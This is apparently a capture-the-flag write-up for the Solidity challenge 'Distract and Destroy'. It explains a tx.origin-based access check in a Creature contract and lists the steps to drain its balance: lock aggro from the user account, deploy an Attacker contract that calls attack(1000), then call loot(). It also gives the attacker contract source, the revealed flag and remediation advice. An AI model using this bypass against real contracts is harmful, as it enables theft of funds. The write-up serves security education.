# Distract and Destroy :  Technical Writeup

## Challenge overview
A Solidity smart contract challenge. The user EOA receives a private key and ETH on a local Anvil-like chain (chain ID `0x7a69` / 31337). Two contracts are deployed by `Setup`:
- `Creature` (the target): holds 10 wei, has `lifePoints = 1000`, `aggro` (address).
- `Setup`: immutable `TARGET` reference; `isSolved()` is true when `address(TARGET).balance == 0`.

Goal: make `isSolved()` return true, then `GET /flag` to retrieve the flag.

## Contract analysis

### `Creature.sol`
```solidity
uint256 public lifePoints;
address public aggro;

constructor() payable { lifePoints = 1000; }

function attack(uint256 _damage) external {
    if (aggro == address(0)) {
        aggro = msg.sender;           // locked on first call
    }
    if (_isOffBalance() && aggro != msg.sender) {
        lifePoints -= _damage;        // damage only here
    } else {
        lifePoints -= 0;
    }
}

function loot() external {
    require(lifePoints == 0, "Creature is still alive!");
    payable(msg.sender).transfer(address(this).balance);
}

function _isOffBalance() private view returns (bool) {
    return tx.origin != msg.sender;   // vulnerability
}
```

Key observations:
1. `aggro` is set to `msg.sender` on the **first** `attack()` call and is immutable thereafter.
2. `_isOffBalance()` compares `tx.origin` (original transaction signer) with `msg.sender` (immediate caller). When an EOA calls directly, they are equal → false. When a contract calls, they differ → true (as long as the EOA is the transaction origin).
3. Damage requires **both** `tx.origin != msg.sender` **and** `aggro != msg.sender`.
4. `loot()` requires `lifePoints == 0` and sweeps the contract balance to `msg.sender`.

### `Setup.sol`
```solidity
Creature public immutable TARGET;

constructor() payable {
    require(msg.value == 1 ether);
    TARGET = new Creature{value: 10}();
}

function isSolved() public view returns (bool) {
    return address(TARGET).balance == 0;
}
```

`isSolved()` becomes true only when the `Creature` contract's balance reaches 0 :  i.e., after `loot()` drains it.

## Exploitation path

### Prerequisites
- `aggro` must be an address different from the attacker contract (so `aggro != msg.sender` holds during the contract call).
- The damaging call must originate from a contract (so `tx.origin != msg.sender`), with `tx.origin` being our user EOA.

### Execution
1. **Lock `aggro` to the user EOA.** Call `Creature.attack(1)` (or any value) directly from the EOA. `aggro` was `address(0)`, so it becomes the EOA. Since `_isOffBalance()` is false for a direct EOA call, no damage is applied :  but `aggro` is now locked.
2. **Deploy an `Attacker` contract** whose `go()` calls `Creature.attack(1000)`, passing the `Creature` address in the constructor.
3. **Call `Attacker.go()` from the EOA.** `tx.origin` = EOA, `msg.sender` = `Attacker` contract → `_isOffBalance()` is true. `aggro` (EOA) != `msg.sender` (Attacker) → true. `lifePoints -= 1000` → 0.
4. **Call `Creature.loot()` from the EOA.** Precondition `lifePoints == 0` holds; contract balance (10 wei) transfers to the EOA.
5. `Setup.isSolved()` → `address(TARGET).balance == 0` → true.
6. `GET /flag` → `HTB{tx.0r1gin_c4n_74k3_d0wn_4_m0n5732}`.

## Why a single direct call isn't enough
If you call `Creature.attack(1000)` directly from the EOA twice:
- First call: `aggro` = EOA, but `_isOffBalance()` false → no damage.
- Second call: `aggro` (EOA) == `msg.sender` (EOA) → second condition false → no damage.

Direct EOA calls can never satisfy both conditions simultaneously. The contract indirection is mandatory.

## Attacker contract (Solidity)
```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

interface ICreature { function attack(uint256) external; }

contract Attacker {
    ICreature public target;
    constructor(address _target) { target = ICreature(_target); }
    function go() external { target.attack(1000); }
}
```

## Verification (actual execution)
- Chain ID: `0x7a69` (31337)
- User EOA: `0x8a31f9e9C40Dc63bA1CE5fed3525830824c943cE`
- `Creature`: `0x1251bBf6F2A82dF9fc41A1981A9AfC4E26Af7AA6`
- After `aggro` lock: receipt status 1.
- Attacker deployed: `0xC8d7815F1705c101144ffD8C7650FB3350130009`
- `go()` call: receipt status 1.
- `lifePoints` read back: `0`.
- `loot()` call: receipt status 1.
- `Creature` balance: `0`.
- `GET /flag`: `HTB{tx.0r1gin_c4n_74k3_d0wn_4_m0n5732}`.

## Remediation
- Replace `tx.origin != msg.sender` checks with `msg.sender`-based authorization (e.g., OpenZeppelin `Ownable`/`AccessControl`).
- Never gate security-critical logic on `tx.origin` alone; it is the transaction origin, not the immediate caller.
- Initialize `aggro` via an explicit owner-settable function rather than first-call capture.
- Add a re-entrancy guard / checks-effects-interactions ordering on `loot()` for production contracts (though not needed to solve this CTF).
